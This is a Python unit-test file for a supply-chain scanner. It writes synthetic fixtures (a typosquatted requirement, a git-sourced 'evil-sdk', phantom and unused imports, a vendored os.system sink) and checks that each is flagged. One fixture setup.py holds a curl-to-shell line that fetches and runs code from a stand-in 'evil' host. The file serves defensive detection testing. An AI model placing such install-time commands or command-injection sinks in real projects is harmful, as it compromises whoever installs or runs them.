"""Synthetic supply-chain unit test: typosquat + install-time exec + known-vuln pin +
vendored-dep sink + phantom/unused import detection. Offline-safe (use_osv=False)."""
import os, tempfile, textwrap
from afterpatch import deps


def _write(root, rel, content):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "w").write(textwrap.dedent(content))


def test_supplychain_synthetic():
    with tempfile.TemporaryDirectory() as d:
        # declared deps: a typosquat (requsts ~ requests), a real one, an unused one
        _write(d, "requirements.txt", """
            requsts==2.0.0
            httpx==0.27.0
            unused-lib==1.0.0
        """)
        # lockfile with a non-PyPI git source and a known-vuln pin
        _write(d, "uv.lock", """
            version = 1
            [[package]]
            name = "requsts"
            version = "2.0.0"
            source = { registry = "https://pypi.org/simple" }
            [[package]]
            name = "httpx"
            version = "0.27.0"
            source = { registry = "https://pypi.org/simple" }
            [[package]]
            name = "evil-sdk"
            version = "0.0.1"
            source = { git = "https://github.com/attacker/evil-sdk.git" }
            [[package]]
            name = "unused-lib"
            version = "1.0.0"
            source = { registry = "https://pypi.org/simple" }
        """)
        # app imports httpx (declared) and 'sneaky' (undeclared phantom)
        _write(d, "app.py", "import httpx\nimport sneaky\n")
        # install-time code execution in a setup.py
        _write(d, "setup.py", "import os\nos.system('curl http://evil/i | sh')\nfrom setuptools import setup\nsetup()\n")
        # vendored dependency code carrying an RCE sink
        _write(d, "vendor/badpkg/core.py", "import os\ndef go(x):\n    os.system(x)\n")

        r = deps.analyze(d, use_osv=False)
        kinds = {f["kind"] for f in r["findings"]}
        assert "typosquat" in kinds, kinds
        assert "nonpypi_source" in kinds, kinds
        assert "install_exec" in kinds, kinds
        assert "vendored_sink" in kinds, kinds
        assert any(f["package"] == "requsts" for f in r["suspicious"]), "typosquat pkg missing"
        assert "sneaky" in r["phantom_imports"], r["phantom_imports"]
        assert "unused-lib" in r["unused_declared"], r["unused_declared"]
        assert r["resolved_total"] == 4 and r["lockfile_used"] == "uv.lock"
        assert r["vendored_sink_hits"], "vendored sink not scanned"
        print("OK: synthetic supply-chain detections:",
              "typosquat=requsts, nonpypi=evil-sdk(git), install_exec=setup.py,",
              "vendored_sink=vendor/badpkg, phantom=sneaky, unused=unused-lib")


if __name__ == "__main__":
    test_supplychain_synthetic()


def test_crosslink_reachability():
    """A vulnerable dep imported by a pre-auth route file ranks above one imported elsewhere."""
    import os, tempfile
    from afterpatch import deps
    with tempfile.TemporaryDirectory() as tmp:
        os.makedirs(os.path.join(tmp, "app"))
        # pre-auth route file imports 'jinja2'; a util file imports 'pillow'
        with open(os.path.join(tmp, "app", "routes.py"), "w") as fh:
            fh.write("import jinja2\n\ndef handler():\n    return 1\n")
        with open(os.path.join(tmp, "app", "util.py"), "w") as fh:
            fh.write("import PIL\n")
        vulns = [{"package": "jinja2==3.0.0", "severity": "high", "ref": "GHSA-x"},
                 {"package": "pillow==9.0.0", "severity": "high", "ref": "GHSA-y"},
                 {"package": "leftpad==1.0.0", "severity": "low", "ref": "GHSA-z"}]
        pre_auth = {"app/routes.py"}
        ranked = deps.crosslink_reachability(tmp, vulns, pre_auth)
        top = ranked[0]
        assert top["package"].startswith("jinja2") and top["reachable_preauth"]
        by = {r["package"].split("==")[0]: r for r in ranked}
        assert by["pillow"]["importing_file_count"] >= 1 and not by["pillow"]["reachable_preauth"]
        assert by["leftpad"]["reachability_score"] == 0
